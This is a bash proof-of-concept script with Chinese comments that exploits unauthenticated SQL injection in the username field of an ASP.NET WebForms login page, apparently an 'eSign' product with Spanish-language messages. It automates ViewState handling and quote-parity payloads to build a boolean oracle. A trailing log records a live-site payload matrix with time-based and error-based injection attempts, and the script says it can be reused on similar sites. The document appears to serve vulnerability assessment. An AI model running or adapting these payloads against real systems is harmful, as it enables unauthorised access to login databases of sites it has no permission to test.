#!/usr/bin/env bash
# ASP.NET WebForms 登录页 —— 用户名未认证 SQL 注入（访问日志 INSERT / 引号奇偶布尔 oracle）
# 用法: bash esign_webforms_login_sqli.sh https://<HOST>
#
# 前置条件
#   1. 站点是 .NET WebForms：GET /Index.aspx 返回 200，页面含
#      name="__VIEWSTATE" / name="__VIEWSTATEGENERATOR" / name="__EVENTVALIDATION"
#   2. 登录表单字段名为 ctl00$MainContent$txtUsuario / txtPassword / btnLogin（非此命名时按页面改）
#   3. 无需任何凭据
#
# 判据（两句西语原文，二选一）
#   阴性(偶数引号/SQL 平衡): "Usuario o contraseña incorrecta."
#   阳性(奇数引号/语法打断): "Error al efectuar inserción de log de acceso."
#
# 失败时的常见原因
#   · 没重新 GET /Index.aspx 取 __VIEWSTATE/__EVENTVALIDATION → 500 或 Event validation 错误
#   · 本机跑代理 → 拿到代理页（必须 --noproxy '*'；python 侧 requests 需 trust_env=False）
#   · 本机 python3 对目标 TLS 握手失败 → 改用 curl / curl_cffi(impersonate=chrome)
#   · 站点改版/换语言 → 两句原文都找不到，先打印页面 title 与 MessageBoxLogin 文本再判断

set -u
T="${1:?usage: $0 https://<HOST>}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
CK=$(mktemp)

inject() {
  local user="$1" vs vsg ev
  curl -sS --noproxy '*' -A "$UA" -c "$CK" -b "$CK" "$T/Index.aspx" -o /tmp/es_login.html
  vs=$(grep -o 'name="__VIEWSTATE"[^>]*value="[^"]*"'  /tmp/es_login.html | sed 's/.*value="//;s/"$//')
  vsg=$(grep -o 'name="__VIEWSTATEGENERATOR"[^>]*value="[^"]*"' /tmp/es_login.html | sed 's/.*value="//;s/"$//')
  ev=$(grep -o 'name="__EVENTVALIDATION"[^>]*value="[^"]*"' /tmp/es_login.html | sed 's/.*value="//;s/"$//')
  [ -z "$vs" ] && { echo "[!] 未取到 __VIEWSTATE，页面可能不是该登录页"; return 2; }

  curl -sS --noproxy '*' -A "$UA" -c "$CK" -b "$CK" -X POST "$T/Index.aspx" \
    --data-urlencode "__EVENTTARGET=" \
    --data-urlencode "__EVENTARGUMENT=" \
    --data-urlencode "__VIEWSTATE=$vs" \
    --data-urlencode "__VIEWSTATEGENERATOR=$vsg" \
    --data-urlencode "__EVENTVALIDATION=$ev" \
    --data-urlencode "ctl00\$MainContent\$txtUsuario=$user" \
    --data-urlencode "ctl00\$MainContent\$txtPassword=x" \
    --data-urlencode "ctl00\$MainContent\$btnLogin=Ingresar" \
    -o /tmp/es_r.html >/dev/null

  if grep -q 'Error al efectuar inserción de log de acceso' /tmp/es_r.html; then
    echo "user=[$user] -> SQLE (注入成立)"
  elif grep -q 'Usuario o contraseña incorrecta' /tmp/es_r.html; then
    echo "user=[$user] -> AUTH_FAIL (阴性对照)"
  else
    echo "user=[$user] -> 未识别回显，检查 /tmp/es_r.html"
  fi
}

# ---- 最小验证：奇偶二分即可结论 ----
inject "zz"        # 阴性对照：无引号 → AUTH_FAIL
inject "z'"        # 奇数引号 → SQLE，证明用户名被直接拼进 SQL
inject "z''"       # 偶数引号 → AUTH_FAIL，SQL 重新平衡
inject "z'''"      # 奇数引号 → SQLE，信道稳定可二分

# ---- 可选：进一步探注入上下文（仍在 INSERT 的 VALUES 内，勿假设可直接 UNION） ----
# inject "z' OR '1'='1"
# inject "z'; --"

rm -f "$CK"


# ============================================================================
# 后果上限实证（2026-11-14 现网复核；同站同入口；全程只读、低速率）
# ============================================================================
# 结论前置：注入为真，但当前「只有 DB 异常 oracle + 未参数化写路径实证」，
#          没有拿到任何数据外带信道 ⇒ 报 high，不要报 critical，
#          也不要再在时间盲/报错外带上投入时间。
#
# 环境与手法
#   curl --noproxy '*'，普通 Chrome UA，txtPassword 恒为 x，
#   每发先 GET /Index.aspx 取 fresh 视图态，请求间隔 >= 3.4s。
#
# A. 引号奇偶矩阵（同一 fresh 视图态 POST，字节级稳定、可重复）
#   txtUsuario=zz    -> 200 / 25352B  「No se pudo iniciar sesión con el usuario: zz. Usuario o contraseña incorrecta.」 = AUTH_FAIL
#   txtUsuario=z'    -> 200 / 25385B  「...usuario: z'. Error al efectuar inserción de log de acceso.」            = SQLE
#   txtUsuario=z'    -> 200 / 25384B  重发仍 SQLE（稳定）
#   txtUsuario=z''   -> 200 / 25364B  AUTH_FAIL（'' 被当作转义引号 ⇒ 值在字符串字面量内）
#   txtUsuario=z'''  -> 200 / 25402B  SQLE
#   txtUsuario=z'''' -> AUTH_FAIL
#   txtUsuario=z''x  -> AUTH_FAIL
#   → oracle 语义精确等于「拼进 SQL 后该 INSERT 是否语法合法」。
#
# B. 上下文/结构档（全部 SQLE，错误文案逐字固定，无差异）
#   z');--   z'--   z' /*   zzz'||'   z'+CASE...+'   z'||CASE...||'
#   z',NULL)/*   z','x   z',NULL x2..x7   z')--
#   → 1–8 个位置值、注释、堆叠、+ / || 拼接都无法把值闭合出可求值表达式。
#
# C. 外带信道穷尽（全部失败）
#   布尔：z' AND '1'='1 与 z' AND '1'='2  -> 正文逐字同构（均 25436B），无真/假分叉
#   时间(MSSQL)：z';WAITFOR DELAY '0:0:5'--        -> 0.88s（无 5s 延迟）
#   时间(PG)：    z'||(SELECT '' FROM pg_sleep(5))||' -> 0.71s（无 5s 延迟）
#   报错型(MSSQL)：z' AND 1=CONVERT(int,@@version)--   -> 固定文案，不泄露库版本/库名
#   报错型(Oracle)：z'||(SELECT TO_CHAR(1/0) FROM dual)||' -> 固定文案，无回显
#   → 不要因为「报错文案里带 log 字样」就当成报错注入可外带。
#
# D. 负控（防假阳性/防误判过滤）
#   无引号 zz|zz / zz+zz / zz;zz / zz--zz  全 AUTH_FAIL  ⇒ 应用层没有字符过滤，二分来自 SQL 语法
#   随机路径 /zzq57285_nonexistent.aspx    -> 302 DefaultError.aspx（与 200 可区分）
#   不带 __VIEWSTATE 的 POST               -> 302「Invalid postback or callback argument. Event validation is enabled」
#                                            ⇒ 必须 fresh 视图态，否则会把防护响应误读成阴性
#
# 产物（可复核对齐）：results.tsv、post_*.html、get_*.html、neg_rand.html、ctl_noviewstate.html
#
# 复用提示
#   同形态站点（eSign / 电子签章 / .NET WebForms 外部登录页 + 西语文案）可直接套本脚本；
#   若两句原文不存在，先打印 <span id="MessageBoxLogin" ...> 的实际文案再改判据。
# ============================================================================